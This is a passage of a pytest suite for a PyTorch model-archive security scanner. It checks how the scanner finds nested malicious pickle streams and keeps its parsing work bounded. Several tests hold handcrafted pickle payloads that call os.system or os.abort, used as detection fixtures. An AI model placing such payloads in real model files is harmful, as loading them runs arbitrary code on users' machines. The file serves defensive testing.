    result = _scan_referenced_float_storage_blob(tmp_path, "crossing-fallback.pt", b"X\xff\xff\xff\x7f" + value)
    _assert_context_discovery_incomplete(result)


@pytest.mark.parametrize("operand", [b"\x82\x01)R.", b"cos\nsystem\n)R."])
def test_pytorch_zip_context_numeric_ownership_keeps_contained_stream(operand: bytes) -> None:
    value = b"\x8b" + len(operand).to_bytes(4, "little") + operand + b"."
    assert PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at(value, 0) == (0, 5, 5 + len(operand))
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is False
    assert PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False) is False


@pytest.mark.parametrize("name_size", [8192 + 32, 70000])
@pytest.mark.parametrize("complete", [False, True])
def test_pytorch_zip_context_numeric_ownership_long_crossing_is_incomplete(
    tmp_path: Path, name_size: int, complete: bool
) -> None:
    stream = b"cos" + b"a" * name_size + b"\nrun\n"
    stream += b")R." if complete else b"X\xff\xff\xff\x7f" + b"a" * 32
    value = b"K" + stream
    budget = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]

    assert PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at(value, 0, work_budget_remaining=budget) is None
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)
    result = _scan_referenced_float_storage_blob(tmp_path, "long-crossing.pt", b"X\xff\xff\xff\x7f" + value)
    _assert_context_discovery_incomplete(result)
    if name_size > pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES:
        assert budget[0] < 0


def test_pytorch_zip_context_numeric_ownership_requires_independent_stack() -> None:
    value = b"K" + b"R."
    assert PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at(value, 0) == (0, 1, 2)
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is False


def test_pytorch_zip_context_numeric_ownership_exhaustion_preserves_candidate(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value = b"Kcos\nabort\n)R."
    budget = [1]

    def unexpected_parse(*args: object, **kwargs: object) -> Iterator[Any]:
        raise AssertionError("an exhausted ownership probe must not parse")

    monkeypatch.setattr(pytorch_zip_scanner_module.pickletools, "genops", unexpected_parse)
    assert PyTorchZipScanner._raw_nested_pickle_literal_span_starting_at(value, 0, work_budget_remaining=budget) is None
    assert budget == [-1]


@pytest.mark.parametrize("name_size", [8192 + 32, 70000])
@pytest.mark.parametrize("valid", [False, True])
def test_pytorch_zip_context_numeric_ownership_punctuation_names(tmp_path: Path, name_size: int, valid: bool) -> None:
    name = (b"" if valid else b"\xff") + b"!" + b"a" * name_size
    payload = b"c" + name + b"\nrun\n."
    resolved: list[tuple[str, str]] = []

    class RecordingUnpickler(pickle.Unpickler):
        def find_class(self, module: str, name: str) -> type[object]:
            resolved.append((module, name))
            return object

    if valid:
        RecordingUnpickler(io.BytesIO(payload)).load()
        assert resolved == [(name.decode(), "run")]
    else:
        with pytest.raises(UnicodeDecodeError):
            RecordingUnpickler(io.BytesIO(payload)).load()
        assert resolved == []

    storage = b"X\xff\xff\xff\x7fG" + payload
    result = _scan_referenced_float_storage_blob(tmp_path, "numeric-punctuation-name.pt", storage)
    if valid:
        _assert_context_discovery_incomplete(result)
    else:
        assert result.success is True
        assert result.metadata["pickle_verdict"] == "clean"
        assert should_cache_scan_result(result.to_dict()) is True


@pytest.mark.parametrize("family", ["continuation", "structural"])
def test_pytorch_zip_literal_work_budget_bounds_repeated_suffixes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, family: str
) -> None:
    if family == "continuation":
        value = b"X\xff\xff\xff\x7f" + b"C\x01P0" * 1000 + b"N."
    else:
        value = b"X\xff\xff\xff\x7f" + b"S'p'\n0" * 1365 + b"N."
    opcode_visits = 0
    original = pickletools.genops

    def counted_genops(sample: Any) -> Iterator[Any]:
        nonlocal opcode_visits
        for operation in original(sample):
            opcode_visits += 1
            yield operation

    name = f"literal-work-{family}.pt"
    with monkeypatch.context() as patch:
        patch.setattr(pickletools, "genops", counted_genops)
        result = _scan_referenced_float_storage_blob(tmp_path, name, value)

    # Each admitted suffix has a fixed number of parser passes; the shared
    # byte allowance bounds both repeated continuation and structural work.
    assert opcode_visits < 8 * pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert result.metadata["pickle_verdict"] == "clean"
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert any(
        "literal inspection work allowance exhausted" in entry["exception"]
        for check in result.checks
        for entry in check.details.get("entries", [])
    )
    assert should_cache_scan_result(result.to_dict()) is False
    _assert_pytorch_zip_inconclusive_not_cached(
        tmp_path / name,
        tmp_path / f"cache-literal-work-{family}",
        "pytorch_zip_pickle_discovery_incomplete",
        expected_success=False,
        expected_exit_code=2,
    )


@pytest.mark.parametrize("mode", ["raw", "trailing", "window", "encoded"])
def test_pytorch_zip_literal_work_budget_is_shared_across_helpers_and_recursion(
    monkeypatch: pytest.MonkeyPatch, mode: str
) -> None:
    payload = b"C\x01X0" * 10 + b"S'p'\n0" * 160 + b"N."
    value = b"B" + len(payload).to_bytes(4, "little") + payload + b"."
    remaining = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]
    budget_ids: set[int] = set()
    consumers: set[str] = set()
    admitted_bytes = 0
    original = PyTorchZipScanner._consume_raw_nested_pickle_work_budget

    def consume(budget: list[int], work_bytes: int) -> bool:
        nonlocal admitted_bytes
        budget_ids.add(id(budget))
        consumers.add(sys._getframe(1).f_code.co_name)
        allowed = original(budget, work_bytes)
        if allowed:
            admitted_bytes += work_bytes
        return allowed

    monkeypatch.setattr(PyTorchZipScanner, "_consume_raw_nested_pickle_work_budget", staticmethod(consume))
    if mode == "raw":
        needs_scan = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(
            value, work_budget_remaining=remaining
        )
    elif mode == "trailing":
        needs_scan = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=False, work_budget_remaining=remaining
        )
    elif mode == "window":
        needs_scan = PyTorchZipScanner._raw_nested_window_has_literal_security_stream(
            value, 0, len(value), work_budget_remaining=remaining
        )
    else:
        needs_scan = PyTorchZipScanner._literal_value_has_encoded_nested_security_pickle(
            base64.b64encode(value), work_budget_remaining=remaining
        )

    assert needs_scan is True
    assert remaining == [-1]
    assert budget_ids == {id(remaining)}
    assert 0 < admitted_bytes <= pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    assert "_raw_nested_literal_payload_bounds_for_recursive_scan" in consumers
    assert "_literal_value_has_raw_nested_security_pickle" in consumers


@pytest.mark.parametrize("family", ["continuation", "structural"])
def test_pytorch_zip_literal_work_budget_stops_before_repeated_parsing(
    monkeypatch: pytest.MonkeyPatch, family: str
) -> None:
    calls = 0
    original = pickletools.genops

    def counted_genops(sample: Any) -> Iterator[Any]:
        nonlocal calls
        calls += 1
        yield from original(sample)

    monkeypatch.setattr(pickletools, "genops", counted_genops)
    remaining = [0]
    if family == "continuation":
        assert PyTorchZipScanner._raw_nested_literal_payload_bounds_for_recursive_scan(
            b"C\x01P0N.", 2, 3, work_budget_remaining=remaining
        ) == (2, 3)
    else:
        assert (
            PyTorchZipScanner._raw_nested_binary_opcode_candidate_has_structural_signal(
                b"S'p'\n0N.", [64], work_budget_remaining=remaining
            )
            is True
        )
    assert remaining == [-1]
    assert calls == 0


def test_pytorch_zip_literal_work_budget_keeps_large_coherent_literal_eligible(tmp_path: Path) -> None:
    allowance = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    payload = b"!" * (2 * allowance)
    value = b"B" + len(payload).to_bytes(4, "little") + payload + b"."
    remaining = [allowance]

    assert (
        PyTorchZipScanner._complete_trivial_literal_pickle_has_nested_security_pickle(
            value, work_budget_remaining=remaining
        )
        is False
    )
    assert remaining == [allowance]

    # Stay within the independent member-read limit for the full archive control.
    payload = b"!" * (allowance * 3 // 4)
    value = b"X" + len(payload).to_bytes(4, "little") + payload + b"."
    for name, candidate in (
        ("large-coherent-literal.pt", value),
        ("dense-coherent-literals.pt", b"C\x01P0" * 1000 + b"N."),
    ):
        result = _scan_referenced_float_storage_blob(tmp_path, name, candidate)
        assert result.success is True
        assert "scan_outcome" not in result.metadata
        assert result.metadata["pickle_verdict"] == "clean"
        assert should_cache_scan_result(result.to_dict()) is True


def test_pytorch_zip_literal_work_budget_preserves_malicious_member_precedence(tmp_path: Path) -> None:
    name = "malicious-and-work-exhaustion.pt"
    value = b"X\xff\xff\xff\x7f" + b"C\x01P0" * 1000 + b"N."
    _scan_referenced_float_storage_blob(tmp_path, name, value)
    path = tmp_path / name
    with zipfile.ZipFile(path, "a") as archive:
        archive.writestr("archive/extra.pkl", b"cos\nsystem\n(S'example'\ntR.")

    result = PyTorchZipScanner().scan(str(path))
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert result.metadata["pickle_verdict"] == "malicious"
    assert should_cache_scan_result(result.to_dict()) is False
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)
    assert determine_exit_code(aggregate) == 1


@pytest.mark.parametrize("deferred", [False, True])
def test_pytorch_zip_literal_work_budget_checks_timeout_between_member_probes(
    monkeypatch: pytest.MonkeyPatch, deferred: bool
) -> None:
    scanner = PyTorchZipScanner()
    result = ScanResult(scanner_name="pytorch_zip")
    timeout_checks = 0
    probes: list[str] = []

    def check_timeout() -> None:
        nonlocal timeout_checks
        timeout_checks += 1
        if timeout_checks == (4 if deferred else 2):
            raise TimeoutError("between discovery member probes")

    def probe(
        _archive: zipfile.ZipFile,
        entry: zipfile.ZipInfo,
        _result: ScanResult,
        *,
        defer_padding_probe: list[bool] | None = None,
        **_kwargs: Any,
    ) -> bool:
        probes.append(entry.filename)
        if deferred and defer_padding_probe is not None:
            defer_padding_probe[0] = True
        return False

    monkeypatch.setattr(scanner, "_check_timeout", check_timeout)
    monkeypatch.setattr(scanner, "_trusted_storage_entry_looks_like_pickle", probe)
    validated = pytorch_zip_scanner_module._ValidatedPytorchStorageDataPklMembers(
        storage_keys_by_data_pkl={"archive/data.pkl": {"0", "1"}},
        storage_probe_keys_by_data_pkl={},
        persistent_id_downgrade_keys_by_data_pkl={},
        additional_pid_keys_by_data_pkl={},
        storage_member_sizes_by_data_pkl={},
    )
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr("archive/data/0", b"N.")
        archive.writestr("archive/data/1", b"N.")
    with zipfile.ZipFile(buffer) as archive, pytest.raises(TimeoutError, match="between discovery member probes"):
        scanner._discover_pickle_files(
            archive,
            archive.infolist(),
            result,
            validated_pytorch_storage_data_pkl_members=validated,
        )
    assert len(probes) == (3 if deferred else 1)
    assert "scan_outcome" not in result.metadata


@pytest.mark.parametrize("callable_opcode", [b"cos\nabort\n)R", b"\x82\x01o"])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_context_numeric_ownership_preserves_delayed_mark_callable(
    tmp_path: Path, callable_opcode: bytes, security_signal: bool
) -> None:
    payload = b"(" + b"N0" * 100 + (callable_opcode if security_signal else b"N") + b"."
    value = b"G" + payload
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is security_signal
    assert (
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
        is security_signal
    )
    result = _scan_referenced_float_storage_blob(tmp_path, "delayed-mark-callable.pt", b"X\xff\xff\xff\x7f" + value)
    if security_signal:
        _assert_context_discovery_incomplete(result)
    else:
        assert result.success is True
        assert result.metadata["pickle_verdict"] == "clean"
        assert should_cache_scan_result(result.to_dict()) is True


@pytest.mark.parametrize("marker, width", [(b"T", 4), (b"X", 4), (b"\x8d", 8)])
@pytest.mark.parametrize("mode", ["raw", "trailing"])
def test_pytorch_zip_literal_work_budget_skips_proven_impossible_complete_headers(
    monkeypatch: pytest.MonkeyPatch, marker: bytes, width: int, mode: str
) -> None:
    value = (marker + ((1 << (width * 8 - 1)) - 1).to_bytes(width, "little") + b"!" * 64) * 100
    remaining = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]
    parse_calls = 0
    original = pickletools.genops

    def counted_genops(sample: Any) -> Iterator[Any]:
        nonlocal parse_calls
        parse_calls += 1
        yield from original(sample)

    monkeypatch.setattr(pickletools, "genops", counted_genops)
    if mode == "raw":
        needs_scan = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(
            value, work_budget_remaining=remaining
        )
    else:
        needs_scan = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=False, work_budget_remaining=remaining
        )
    assert needs_scan is False
    assert remaining == [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]
    assert parse_calls == 0


@pytest.mark.parametrize("sample_is_prefix", [False, True])
def test_pytorch_zip_literal_work_budget_preserves_recoverable_prefix_uncertainty(sample_is_prefix: bool) -> None:
    value = b"X" + (100).to_bytes(4, "little") + b"!\x80\x04N"
    remaining = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]

    assert (
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=sample_is_prefix, work_budget_remaining=remaining
        )
        is sample_is_prefix
    )
    assert remaining[0] >= 0


@pytest.mark.parametrize("literal", [b"U\x00", b"\x8c\x00"])
@pytest.mark.parametrize("mode", ["raw", "trailing"])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_literal_work_budget_empty_pop_keeps_candidate_progression(
    monkeypatch: pytest.MonkeyPatch, literal: bytes, mode: str, security_signal: bool
) -> None:
    unit = literal + b"0"
    count = pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES
    value = unit * (count + 1) + (b"cos\nsystem\n)R." if security_signal else b"N.")
    starts: list[int] = []
    original = PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan

    def fallback(
        value: bytes,
        *,
        search_start: int = 0,
        search_end: int | None = None,
        nested_literal_depth: int = 0,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int] | None = None,
        known_size: int | None = None,
    ) -> bool:
        starts.append(search_start)
        return original(
            value,
            search_start=search_start,
            search_end=search_end,
            nested_literal_depth=nested_literal_depth,
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=work_budget_remaining,
            known_size=known_size,
        )

    monkeypatch.setattr(
        PyTorchZipScanner, "_raw_nested_security_pickle_candidate_budget_exhausted_needs_scan", staticmethod(fallback)
    )
    remaining = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]
    if mode == "raw":
        needs_scan = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(
            value, work_budget_remaining=remaining
        )
    else:
        needs_scan = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=False, work_budget_remaining=remaining
        )
    assert needs_scan is security_signal
    assert starts == [count * len(unit)]
    assert remaining[0] >= 0


@pytest.mark.parametrize("mode", ["raw", "trailing"])
def test_pytorch_zip_literal_work_budget_still_inspects_nonempty_popped_literals(mode: str) -> None:
    payload = b"cos\nsystem\n)R."
    value = b"U" + bytes([len(payload)]) + payload + b"0N."
    if mode == "raw":
        needs_scan = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)
    else:
        needs_scan = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
    assert needs_scan is True


@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_literal_work_budget_containing_tail_keeps_crossing_candidate(
    monkeypatch: pytest.MonkeyPatch, security_signal: bool
) -> None:
    long_probe = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    candidate_bytes = pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES
    old_terminal_start = long_probe - 2 * candidate_bytes + 2
    value = bytearray(b"!" * (long_probe + long_probe // 2))
    payload = b"\x8c\x02os\x8c\x06system" + (b"\x93)R." if security_signal else b"00N.")
    start = old_terminal_start - 5
    value[start : start + len(payload)] = payload
    windows: list[tuple[int, int]] = []
    original = PyTorchZipScanner._raw_nested_window_has_literal_security_stream

    def inspect_window(value: bytes, window_start: int, window_end: int, **kwargs: Any) -> bool:
        windows.append((window_start, window_end))
        return original(value, window_start, window_end, **kwargs)

    monkeypatch.setattr(
        PyTorchZipScanner, "_raw_nested_window_has_literal_security_stream", staticmethod(inspect_window)
    )
    remaining = [long_probe]
    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_has_later_structural_signal(
            bytes(value), work_budget_remaining=remaining
        )
        is security_signal
    )
    assert windows == [(len(value) - long_probe, len(value))]
    assert remaining[0] >= 0


def test_pytorch_zip_literal_work_budget_terminal_signal_keeps_known_malicious_precedence(tmp_path: Path) -> None:
    value = b"X\xff\xff\xff\x7f" + b"c!" * 65 + b"!" * 90_000
    value += b"\x8c\x02os\x8c\x06system\x93)R." + b"!" * 8192
    name = "terminal-window-with-malicious-member.pt"
    result = _scan_referenced_float_storage_blob(tmp_path, name, value)
    assert result.success is False
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert all(
        "work allowance exhausted" not in entry["exception"]
        for check in result.checks
        for entry in check.details.get("entries", [])
    )

    path = tmp_path / name
    with zipfile.ZipFile(path, "a") as archive:
        archive.writestr("archive/extra.pkl", b"cos\nsystem\n(S'example'\ntR.")
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)
    assert aggregate.file_metadata[str(path)]["pickle_verdict"] == "malicious"
    assert determine_exit_code(aggregate) == 1


@pytest.mark.parametrize("spooled", [False, True])
@pytest.mark.parametrize("expected_verdict", ["suspicious", "malicious"])
def test_pytorch_zip_preservation_budget_retains_established_verdict(
    tmp_path: Path, spooled: bool, expected_verdict: str
) -> None:
    if expected_verdict == "malicious":
        config = ModelAuditConfig()
        config.severity = {"S201": Severity.MEDIUM}
        set_config(config)
        payload = b"N0" * 50001 + b"cos\nabort\n)R."
    else:
        payload = b"cunknown_module\nUnknown\n" + b"N0" * 50001 + b"."
    model_path = tmp_path / "preservation-verdict.pt"
    with zipfile.ZipFile(model_path, "w") as archive:
        archive.writestr("archive/version", "3\n")
        archive.writestr("archive/data.pkl", payload)

    result = PyTorchZipScanner(config={"pickle_max_memory_read": 0} if spooled else None).scan(str(model_path))

    assert result.metadata["pickle_verdict"] == expected_verdict
    assert not any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
    assert any(issue.severity == IssueSeverity.WARNING for issue in result.issues)
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_literal_preservation_incomplete" in result.metadata["scan_outcome_reasons"]
    assert should_cache_scan_result(result.to_dict()) is False
    outcomes = {record["pickle_filename"]: record for record in result.metadata["pickle_member_outcomes"]}
    assert outcomes["archive/data.pkl"]["pickle_verdict"] == expected_verdict


@pytest.mark.parametrize("security_signal", [False, True], ids=["coherent-benign", "crossing-security"])
@pytest.mark.parametrize("native_case", ["memo-long4", "memo-binint1", "numeric-prefix", "literal-prefix"])
def test_pytorch_zip_context_round5_ownership_native_archives(
    tmp_path: Path, native_case: str, security_signal: bool
) -> None:
    from modelaudit.models import ModelAuditResultModel

    if native_case == "memo-long4":
        body = b"\x80\x04\x8c\x02osq\x00\x8c\x05abortq\x00\x93"
        if security_signal:
            storage = b"N.!\x8b" + len(body).to_bytes(4, "little") + body + b")R."
        else:
            body += b")R."
            storage = b"N.!\x8b" + len(body).to_bytes(4, "little") + body + b"."
    elif native_case == "memo-binint1":
        storage = b"N.!K" + (b"cos\nabort\nq\x00q\x00)R." if security_signal else b"c.")
    elif native_case == "numeric-prefix":
        storage = b"N.Ix\nG"
        storage += b"\x80\x04" if security_signal else b"\x80\x04N.NNNN"
        storage += b"N" * 5000
        if security_signal:
            storage += b"cos\nabort\n)R."
    else:
        start = b"\x8c\x01!."
        tail = b"C\x03\x80\x04N0" if security_signal else b"C\x04\x80\x04N.."
        storage = start + b"!" * (4096 - len(start) - len(tail)) + tail
        storage += b"cos\nsystem\n)R." if security_signal else b"!" * 32

    result = _scan_referenced_float_storage_blob(tmp_path, f"round5-ownership-{native_case}.pt", storage)
    if not security_signal:
        assert result.success is True
        assert result.metadata["pickle_verdict"] == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]
        assert should_cache_scan_result(result.to_dict()) is True
        return

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pickle_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert should_cache_scan_result(result.to_dict()) is False
    assert any("parsing" in issue.message.lower() and "fail" in issue.message.lower() for issue in result.issues)
    aggregate = ModelAuditResultModel(
        bytes_scanned=0,
        files_scanned=1,
        has_errors=False,
        start_time=0.0,
        duration=0.0,
        total_checks=0,
        passed_checks=0,
        failed_checks=0,
    )
    aggregate.aggregate_scan_result_direct(result)
    expected_verdict = "unknown" if native_case == "memo-long4" else "malicious"
    assert result.metadata["pickle_verdict"] == expected_verdict
    assert determine_exit_code(aggregate) == 1


@pytest.mark.parametrize(
    ("memo_prefix", "expected_slots"),
    [
        pytest.param(
            b"Np7\n0Nq\x070Nr\x07\x00\x00\x000\x8c\x02os\x940\x8c\x05abort\x940g1\nh\x02",
            [
                ("LONG_BINPUT", 0),
                ("LONG_BINPUT", 1),
                ("LONG_BINPUT", 2),
                ("LONG_BINPUT", 3),
                ("LONG_BINPUT", 4),
                ("LONG_BINGET", 3),
                ("LONG_BINGET", 4),
            ],
            id="mixed-put-overwrites-use-original-cardinality",
        ),
        pytest.param(
            b"\x8c\x02osq\x010\x8c\x05abort\x940\x8c\x02os\x940"
            b"\x8c\x05abortr\x09\x00\x00\x00\x940h\x01j\x02\x00\x00\x00",
            [
                ("LONG_BINPUT", 0),
                ("LONG_BINPUT", 1),
                ("LONG_BINPUT", 2),
                ("LONG_BINPUT", 3),
                ("LONG_BINPUT", 4),
                ("LONG_BINGET", 2),
                ("LONG_BINGET", 4),
            ],
            id="memoize-overwrites-existing-key",
        ),
        pytest.param(
            b"Nr\xff\xff\xff\x7f0\x8c\x02os\x940\x8c\x05abort\x940j\x01\x00\x00\x00g2\n",
            [("LONG_BINPUT", 0), ("LONG_BINPUT", 1), ("LONG_BINPUT", 2), ("LONG_BINGET", 1), ("LONG_BINGET", 2)],
            id="sparse-large-key",
        ),
    ],
)
def test_pytorch_zip_context_round5_numeric_memo_validation_aliases(
    monkeypatch: pytest.MonkeyPatch, memo_prefix: bytes, expected_slots: list[tuple[str, int]]
) -> None:
    payload = b"\x80\x04" + memo_prefix + b"\x93)R."
    normalized: list[bytes] = []
    original_dis = pickletools.dis

    def capture_dis(sample: bytes | io.BytesIO, **kwargs: Any) -> None:
        normalized.append(sample.getvalue() if isinstance(sample, io.BytesIO) else sample)
        original_dis(sample, **kwargs)

    monkeypatch.setattr(pickletools, "dis", capture_dis)
    assert PyTorchZipScanner._raw_nested_numeric_operand_has_cross_boundary_security_pickle(
        b"K" + payload, 1, 2, work_budget_remaining=[65536]
    )
    assert normalized
    memo_ops = [
        (opcode.name, arg)
        for opcode, arg, _pos in pickletools.genops(normalized[-1])
        if opcode.name in {"PUT", "BINPUT", "LONG_BINPUT", "MEMOIZE", "GET", "BINGET", "LONG_BINGET"}
    ]
    assert memo_ops == expected_slots


@pytest.mark.parametrize(
    "prefix",
    [
        pytest.param(b"Nq\x00q\x00h\x01", id="undefined-after-replacement"),
        pytest.param(b"Np7\n0h\x00", id="undefined-key-is-not-validation-alias"),
        pytest.param(b"Np-1\n", id="negative-put"),
        pytest.param(b"Nq\x00q\x0000", id="underflow-after-replacement"),
        pytest.param(b"(q\x00q\x00", id="memoized-mark"),
        pytest.param(b"\x94", id="memoize-empty-stack"),
    ],
)
@pytest.mark.parametrize("sample_is_prefix", [False, True])
def test_pytorch_zip_context_round5_numeric_memo_validation_rejects_invalid(
    prefix: bytes, sample_is_prefix: bool
) -> None:
    value = b"K\x80\x04" + prefix + b"cos\nabort\n)R."
    assert (
        PyTorchZipScanner._raw_nested_numeric_operand_has_cross_boundary_security_pickle(
            value, 1, 2, sample_is_prefix=sample_is_prefix, work_budget_remaining=[65536]
        )
        is False
    )


def test_pytorch_zip_context_round5_numeric_memo_validation_charges_normalized_bytes(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    payload = b"\x80\x04cos\nabort\nq\x00q\x00q\x00)R."
    budget = [len(payload) + len(payload) + 3 * 3 - 1]

    def unexpected_dis(*args: object, **kwargs: object) -> None:
        raise AssertionError("normalization must be charged before validation")

    monkeypatch.setattr(pickletools, "dis", unexpected_dis)
    assert PyTorchZipScanner._raw_nested_numeric_operand_has_cross_boundary_security_pickle(
        b"K" + payload, 1, 2, work_budget_remaining=budget
    )
    assert budget == [-1]


@pytest.mark.parametrize("entry", ["raw", "trailing", "fallback", "window"])
@pytest.mark.parametrize("sample_is_prefix", [False, True])
def test_pytorch_zip_context_round5_numeric_prefix_routes(entry: str, sample_is_prefix: bool) -> None:
    value = b"G\x80\x04" + b"N" * 64
    if entry == "raw":
        found = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(
            value, sample_is_prefix=sample_is_prefix
        )
    elif entry == "trailing":
        found = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=sample_is_prefix
        )
    elif entry == "fallback":
        found = PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(
            value, sample_is_prefix=sample_is_prefix
        )
    else:
        found = PyTorchZipScanner._raw_nested_window_has_literal_security_stream(
            value, 0, len(value), sample_is_prefix=sample_is_prefix
        )
    assert found is sample_is_prefix


@pytest.mark.parametrize("continuation", [b"0", b"."])
@pytest.mark.parametrize("sample_is_prefix", [False, True])
def test_pytorch_zip_context_round5_literal_prefix_preserves_stop(continuation: bytes, sample_is_prefix: bool) -> None:
    payload = b"\x80\x04N"
    value = b"C" + bytes([len(payload)]) + payload + continuation
    found = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
        value, sample_is_prefix=sample_is_prefix
    )
    assert found is (sample_is_prefix and continuation != b".")


@pytest.mark.parametrize("continuation", [b"N", b"N" + b"!" * 8192])
@pytest.mark.parametrize("sample_is_prefix", [False, True])
def test_pytorch_zip_context_round5_literal_stopped_payload_stays_complete(
    continuation: bytes, sample_is_prefix: bool
) -> None:
    value = b"C\x04\x80\x04N." + continuation
    assert (
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=sample_is_prefix)
        is False
    )


def _assert_round5_memo_reconstruction_work_is_bounded(
    monkeypatch: pytest.MonkeyPatch, value: bytes, mode: str
) -> tuple[int, int]:
    allowance = pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    remaining = [allowance]
    opcode_visits = 0
    reconstruction_bytes = 0
    admitted_bytes = 0
    budget_ids: set[int] = set()
    original_genops = pickletools.genops
    original_parse = PyTorchZipScanner._parsed_prefix_memo_key_offsets_from_start
    original_consume = PyTorchZipScanner._consume_raw_nested_pickle_work_budget

    def genops(sample: Any) -> Iterator[Any]:
        nonlocal opcode_visits
        for operation in original_genops(sample):
            opcode_visits += 1
            yield operation

    def parse(prefix: bytes, *, initial_memo_keys: frozenset[str] = frozenset()) -> dict[str, int]:
        nonlocal reconstruction_bytes
        reconstruction_bytes += len(prefix)
        assert reconstruction_bytes <= admitted_bytes
        return original_parse(prefix, initial_memo_keys=initial_memo_keys)

    def consume(budget: list[int], work_bytes: int) -> bool:
        nonlocal admitted_bytes
        budget_ids.add(id(budget))
        allowed = original_consume(budget, work_bytes)
        if allowed:
            admitted_bytes += work_bytes
        return allowed

    monkeypatch.setattr(pickletools, "genops", genops)
    monkeypatch.setattr(PyTorchZipScanner, "_parsed_prefix_memo_key_offsets_from_start", staticmethod(parse))
    monkeypatch.setattr(PyTorchZipScanner, "_consume_raw_nested_pickle_work_budget", staticmethod(consume))
    if mode == "trusted":
        archive_buffer = io.BytesIO()
        with zipfile.ZipFile(archive_buffer, "w") as archive:
            archive.writestr("archive/data/0", value)
        with zipfile.ZipFile(archive_buffer) as archive, pytest.raises(ValueError, match="work allowance exhausted"):
            PyTorchZipScanner()._trusted_storage_entry_looks_like_pickle(
                archive, archive.infolist()[0], ScanResult(scanner_name="pytorch_zip")
            )
    elif mode == "raw":
        assert (
            PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value, work_budget_remaining=remaining)
            is False
        )
    elif mode == "trailing":
        assert (
            PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
                value, sample_is_prefix=False, work_budget_remaining=remaining
            )
            is False
        )
    else:
        PyTorchZipScanner._parsed_prefix_memo_keys(value, work_budget_remaining=remaining)
        calls_before = reconstruction_bytes
        assert remaining == [-1]
        PyTorchZipScanner._parsed_prefix_memo_keys(value, work_budget_remaining=remaining)
        assert reconstruction_bytes == calls_before
    assert admitted_bytes <= allowance
    assert reconstruction_bytes <= admitted_bytes
    assert opcode_visits <= 4 * allowance
    assert len(budget_ids) <= 1
    return opcode_visits, reconstruction_bytes


